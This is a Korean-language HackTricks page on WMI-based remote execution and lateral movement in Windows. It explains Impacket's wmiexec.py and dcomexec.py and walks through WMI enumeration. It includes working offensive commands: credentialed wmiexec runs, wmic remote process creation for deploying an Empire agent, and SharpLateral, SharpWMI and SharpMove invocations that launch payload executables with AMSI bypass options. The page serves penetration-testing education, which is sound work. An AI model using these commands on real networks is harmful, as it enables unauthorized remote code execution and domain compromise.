# WmiExec

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-it-works-explained"></span>작동 방식 설명

WMI를 사용하면 사용자 이름과 암호 또는 해시를 알고 있는 호스트에서 프로세스를 시작할 수 있습니다. Wmiexec는 WMI를 통해 명령을 실행하여 반대화형 셸 환경을 제공합니다.

**dcomexec.py:** 서로 다른 DCOM 엔드포인트를 사용하는 이 스크립트는 `wmiexec.py`와 유사한 반대화형 셸을 제공합니다. 선택한 `-object` 값으로 엔드포인트가 결정됩니다. 지원되는 객체로는 `MMC20.Application`, `ShellWindows`, `ShellBrowserWindow`가 있으며, 후자는 원래 안내에서 강조한 Shell Browser Window 기법을 제공합니다.<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="impacket-wmi-output-retrieval"></span>Impacket WMI 출력 가져오기

`wmiexec.py`는 제공된 관리자 계정으로 DCOM/WMI를 통해 `Win32_Process.Create`를 호출합니다. 기본적으로 stdout과 stderr을 대상의 `ADMIN$` 공유에 있는 임시 파일로 리디렉션합니다. 파일 이름은 `__`로 시작하고 타임스탬프가 뒤따릅니다. 그런 다음 SMB를 통해 파일을 읽고 삭제합니다. 따라서 출력을 가져오려면 DCOM 액세스와 원격 프로세스가 쓸 수 있고 SMB를 통해 읽을 수 있는 공유가 필요합니다. `-share` 옵션으로 다른 출력 공유를 선택할 수 있습니다. `-nooutput`을 사용하면 SMB 연결을 만들거나 출력을 가져오지 않고 실행합니다.<sup>[[4]](#references)</sup>

`ADMIN$`에서 발견된 `__` 파일은 스테이징된 실행 파일이 아니라 일시적인 명령 결과물일 수 있습니다.<sup>[[4]](#references)[[5]](#references)</sup> 보고된 사례에서는 별도로 DCOM/CIM을 통해 실행한 명령의 [스테이징 및 반환을 위한 Windows 레지스트리 값](../../generic-hacking/exfiltration.md#windows-registry-values-for-staging-and-return)을 사용했습니다. 이는 `wmiexec.py`의 기본 SMB 출력 경로가 아닙니다.<sup>[[5]](#references)</sup>

```bash
wmiexec.py 'DOMAIN/USER:PASSWORD@target' 'whoami'
wmiexec.py -nooutput 'DOMAIN/USER:PASSWORD@target' 'whoami'
```

## <span class="translation-source-anchor" id="wmi-fundamentals"></span>WMI 기초

### <span class="translation-source-anchor" id="namespace"></span>네임스페이스

디렉터리 형태의 계층 구조에서 WMI의 최상위 컨테이너는 \root이며, 그 아래에 네임스페이스라고 하는 추가 디렉터리가 구성됩니다.<sup>[[1]](#references)</sup>
네임스페이스 목록을 표시하는 명령:

```bash
# Retrieval of Root namespaces
gwmi -namespace "root" -Class "__Namespace" | Select Name

# Enumeration of all namespaces (administrator privileges may be required)
Get-WmiObject -Class "__Namespace" -Namespace "Root" -List -Recurse 2> $null | select __Namespace | sort __Namespace

# Listing of namespaces within "root\cimv2"
Get-WmiObject -Class "__Namespace" -Namespace "root\cimv2" -List -Recurse 2> $null | select __Namespace | sort __Namespace
```

네임스페이스에 속한 클래스는 다음 명령으로 나열할 수 있습니다:

```bash
gwmwi -List -Recurse # Defaults to "root\cimv2" if no namespace specified
gwmi -Namespace "root/microsoft" -List -Recurse
```

### <span class="translation-source-anchor" id="classes"></span>**클래스**

win32_process와 같은 WMI 클래스 이름과 해당 클래스가 속한 네임스페이스를 알아야 WMI 작업을 수행할 수 있습니다.
`win32`로 시작하는 클래스 목록을 표시하는 명령:

```bash
Get-WmiObject -Recurse -List -class win32* | more # Defaults to "root\cimv2"
gwmi -Namespace "root/microsoft" -List -Recurse -Class "MSFT_MpComput*"
```

클래스 호출:

```bash
# Defaults to "root/cimv2" when namespace isn't specified
Get-WmiObject -Class win32_share
Get-WmiObject -Namespace "root/microsoft/windows/defender" -Class MSFT_MpComputerStatus
```

### <span class="translation-source-anchor" id="methods"></span>메서드

WMI 클래스의 실행 가능한 함수인 메서드는 하나 이상 실행할 수 있습니다.

```bash
# Class loading, method listing, and execution
$c = [wmiclass]"win32_share"
$c.methods
# To create a share: $c.Create("c:\share\path","name",0,$null,"My Description")
```

```bash
# Method listing and invocation
Invoke-WmiMethod -Class win32_share -Name Create -ArgumentList @($null, "Description", $null, "Name", $null, "c:\share\path",0)
```

## <span class="translation-source-anchor" id="wmi-enumeration"></span>WMI 열거

### <span class="translation-source-anchor" id="wmi-service-status"></span>WMI 서비스 상태

WMI 서비스가 작동 중인지 확인하는 명령:

```bash
# WMI service status check
Get-Service Winmgmt

# Via CMD
net start | findstr "Instrumentation"
```

### <span class="translation-source-anchor" id="system-and-process-information"></span>시스템 및 프로세스 정보

WMI를 통해 시스템 및 프로세스 정보 수집:

```bash
Get-WmiObject -ClassName win32_operatingsystem | select * | more
Get-WmiObject win32_process | Select Name, Processid
```

공격자에게 WMI는 시스템이나 도메인의 민감한 데이터를 열거하는 강력한 도구입니다.<sup>[[1]](#references)</sup>

```bash
wmic computerystem list full /format:list
wmic process list /format:list
wmic ntdomain list /format:list
wmic useraccount list /format:list
wmic group list /format:list
wmic sysaccount list /format:list
```

명령을 신중하게 구성하면 로컬 관리자나 로그인한 사용자와 같은 특정 정보를 WMI에 원격으로 쿼리할 수 있습니다.

### <span class="translation-source-anchor" id="manual-remote-wmi-querying"></span>**WMI 원격 수동 쿼리**

특정 WMI 쿼리를 통해 원격 시스템의 로컬 관리자와 로그인한 사용자를 은밀하게 식별할 수 있습니다. `wmic`은 텍스트 파일에서 명령을 읽어 여러 노드에서 동시에 실행하는 기능도 지원합니다.<sup>[[1]](#references)</sup>

WMI를 통해 Empire 에이전트 배포와 같은 프로세스를 원격으로 실행하려면 다음 명령 구조를 사용합니다. 실행이 성공하면 반환 값은 "0"입니다.<sup>[[1]](#references)</sup>

```bash
wmic /node:hostname /user:user path win32_process call create "empire launcher string here"
```

이 과정은 원격 실행과 시스템 열거를 위한 WMI의 기능을 보여 주며, 시스템 관리와 침투 테스트 모두에서 유용하게 활용될 수 있음을 강조합니다.

## <span class="translation-source-anchor" id="automatic-tools"></span>자동화 도구

- [**SharpLateral**](https://github.com/mertdas/SharpLateral):

```bash
SharpLateral redwmi HOSTNAME C:\\Users\\Administrator\\Desktop\\malware.exe
```

- [**SharpWMI**](https://github.com/GhostPack/SharpWMI)

```bash
SharpWMI.exe action=exec [computername=HOST[,HOST2,...]] command=""C:\\temp\\process.exe [args]"" [amsi=disable] [result=true]
# Stealthier execution with VBS
SharpWMI.exe action=executevbs [computername=HOST[,HOST2,...]] [script-specification] [eventname=blah] [amsi=disable] [time-specs]
```

- [**https://github.com/0xthirteen/SharpMove**](https://github.com/0xthirteen/SharpMove):

```bash
SharpMove.exe action=query computername=remote.host.local query="select * from win32_process" username=domain\user password=password
SharpMove.exe action=create computername=remote.host.local command="C:\windows\temp\payload.exe" amsi=true username=domain\user password=password
SharpMove.exe action=executevbs computername=remote.host.local eventname=Debug amsi=true username=domain\\user password=password
```

- **Impacket의 `wmiexec`** 을 사용할 수도 있습니다.


## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [자격 증명을 사용해 Windows 시스템 장악하기 - 3부(WMI 및 WinRM)](https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-3-wmi-and-winrm/)
- [2] [Fortra Impacket – dcomexec.py](https://github.com/fortra/impacket/blob/master/examples/dcomexec.py)
- [3] [Impacket 도구 모음 초보자 가이드, 1부 – Hacking Articles(인터넷 아카이브)](https://web.archive.org/web/20190822180831/https://www.hackingarticles.in/beginners-guide-to-impacket-tool-kit-part-1/)
- [4] [Fortra Impacket – wmiexec.py](https://github.com/fortra/impacket/blob/master/examples/wmiexec.py)
- [5] [Bitdefender – 3AM, 유럽 학교 공격](https://www.bitdefender.com/en-us/blog/businessinsights/3am-ransomware-hybrid-ai-attack)


{{#include ../../banners/hacktricks-training.md}}
